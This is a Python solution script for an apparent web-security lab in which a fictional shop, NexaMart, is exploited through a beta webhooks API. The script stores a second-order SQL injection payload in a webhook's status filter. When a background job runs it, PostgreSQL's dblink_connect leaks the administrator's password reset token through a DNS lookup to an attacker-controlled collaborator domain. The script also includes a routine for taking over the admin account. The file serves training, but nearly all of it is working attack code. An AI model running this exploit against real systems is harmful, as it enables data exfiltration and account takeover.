#!/usr/bin/env python3
"""REST-INS-03: Webhook test deliveries. Complete solution script.

Sends the administrator's reset token to the collaborator through the beta webhooks: the account endpoint's
Link header reveals them, a webhook's status filter is stored safely, and the background job that prepares a
test delivery concatenates it. Nothing comes back, so the database calls out with dblink.

Usage: python3 solve.py --shop http://127.0.0.1:8380 --cookie '<nexamart_session of the launched tab>' \
           --collab <your collaborator domain from the lab page>

Standard library only, no internet needed; runs in under a minute.
"""
import argparse
import http.cookies
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

LEARNER = ("casey.morgan", "NexaShop!24")
NEW_PASSWORD = "Takeover-Pass-2024!"
TOKEN_ALPHABET = "0123456789abcdefghijklmnopqrstuvwxyz"  # reset tokens: 20 lowercase letters and digits


class Failed(Exception):
    """A step did not answer as the vulnerable build does (for example on the patched build)."""


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


class Shop:
    """A small HTTP client for the shop: keeps its cookies and does not follow redirects."""

    def __init__(self, base: str, cookie: str):
        self.base = base.rstrip("/")
        self.cookies = {"nexamart_session": cookie}
        self.opener = urllib.request.build_opener(_NoRedirect)

    def request(self, method, path, body=None, headers=None):
        headers = dict(headers or {})
        headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in self.cookies.items())
        if isinstance(body, str):
            body = body.encode("utf-8")
        req = urllib.request.Request(self.base + path, data=body, headers=headers, method=method)
        try:
            with self.opener.open(req, timeout=60) as r:
                status, hdrs, data = r.status, r.headers, r.read()
        except urllib.error.HTTPError as e:
            status, hdrs, data = e.code, e.headers, e.read()
        for raw in hdrs.get_all("Set-Cookie") or []:
            jar = http.cookies.SimpleCookie()
            jar.load(raw)
            self.cookies.update({name: morsel.value for name, morsel in jar.items()})
        return status, {k.lower(): v for k, v in hdrs.items()}, data.decode("utf-8", "replace")


def call(shop, method, path, key=None, body=None, headers=None):
    """One API request; JSON bodies are encoded here. Returns (status, headers, parsed JSON or None, text)."""
    headers = dict(headers or {})
    if key:
        headers["Authorization"] = f"Bearer {key}"
    if body is not None and not isinstance(body, (str, bytes)):
        body = json.dumps(body)
        headers.setdefault("Content-Type", "application/json")
    status, hdrs, text = shop.request(method, path, body, headers)
    try:
        data = json.loads(text)
    except ValueError:
        data = None
    return status, hdrs, data, text


def post_form(shop, path, fields, page=None):
    status, _, html = shop.request("GET", page or path)
    m = re.search(r'name="csrf_token" value="([^"]+)"', html)
    if not m:
        raise Failed(f"no form on {page or path} (HTTP {status})")
    body = urllib.parse.urlencode(dict(fields, csrf_token=m.group(1)))
    return shop.request("POST", path, body, {"Content-Type": "application/x-www-form-urlencoded"})


def sign_in(shop, username, password):
    status, headers, _ = post_form(shop, "/account/login", {"username": username, "password": password})
    if status != 302:
        raise Failed(f"could not sign in as {username}")
    return headers.get("location", "")


def api_key(shop):
    """The signed-in account's API key, from the account page."""
    _, _, html = shop.request("GET", "/account")
    m = re.search(r'value="(nxk_[0-9]+_[0-9a-f]{24})"', html)
    if not m:
        raise Failed("no API key on the account page")
    return m.group(1)


def bisect(oracle, alphabet=TOKEN_ALPHABET, length=20):
    """Read a secret one character at a time; oracle(position, code) answers: is that character's code > code?"""
    out = ""
    for pos in range(1, length + 1):
        lo, hi = 0, len(alphabet) - 1
        while lo < hi:
            mid = (lo + hi) // 2
            if oracle(pos, ord(alphabet[mid])):
                lo = mid + 1
            else:
                hi = mid
        out += alphabet[lo]
        print(f"  {pos:2d}/{length} {out}", file=sys.stderr)
    return out


def take_over(shop, token):
    """Use the reset token, choose a new password and sign in as administrator."""
    page = f"/account/reset-password?token={token}"
    if 'name="confirm"' not in shop.request("GET", page)[2]:
        raise Failed(f"the reset page rejected the token {token!r}")
    status, _, _ = post_form(shop, "/account/reset-password",
                             {"token": token, "password": NEW_PASSWORD, "confirm": NEW_PASSWORD}, page=page)
    if status != 302:
        raise Failed("the new password was not accepted")
    if "/admin" not in sign_in(shop, "administrator", NEW_PASSWORD):
        raise Failed("signed in, but not to the back office")


def main(solve):
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--shop", default="http://127.0.0.1:8380", help="the shop's URL (default: %(default)s)")
    parser.add_argument("--cookie", required=True, help="the nexamart_session cookie of the tab the lab opened")
    parser.add_argument("--collab", default="", help="your collaborator domain, from the lab page (out-of-band labs)")
    args = parser.parse_args()
    started = time.monotonic()
    try:
        result = solve(Shop(args.shop, args.cookie), args)
    except Failed as exc:
        sys.exit(f"Failed: {exc}")
    print(f"Done in {time.monotonic() - started:.0f} s: {result}")


def solve(shop, args):
    if not args.collab:
        raise Failed("pass --collab with the collaborator domain shown on the lab page")
    sign_in(shop, *LEARNER)
    key = api_key(shop)
    # 1. The documented account endpoint links to a beta resource that the OpenAPI document leaves out.
    _, headers, _, _ = call(shop, "GET", "/api/v2/account", key)
    m = re.search(r'<([^>]+)>;\s*rel="webhooks"', headers.get("link", ""))
    if not m:
        raise Failed("no webhooks link")
    hooks = m.group(1)

    # 2. A webhook's filter is stored safely; its test delivery runs later, in a background job.
    def test_delivery(status_filter):
        status, _, hook, _ = call(shop, "POST", hooks, key, {"url": "https://hooks.example.net/nexamart",
                                                             "event": "order.shipped",
                                                             "filter": {"status": status_filter}})
        if status != 201:
            raise Failed(f"the webhook was not created ({status})")
        if call(shop, "POST", hook["test"], key)[0] != 202:
            raise Failed("the test delivery was not queued")
        return hook["id"]

    test_delivery("shipped")
    # 3. Out of band: a stacked statement makes PostgreSQL resolve <token>.<collaborator>.
    payload = (f"x'; SELECT dblink_connect('host='||(SELECT token FROM password_resets WHERE user_id=1)||"
               f"'.{args.collab} user=a password=a')--")
    test_delivery(payload)
    time.sleep(4)  # the job runs about 1.5 s after the request
    return f"queued; the lab page's collaborator log shows a lookup of <reset token>.{args.collab}"


if __name__ == "__main__":
    main(solve)
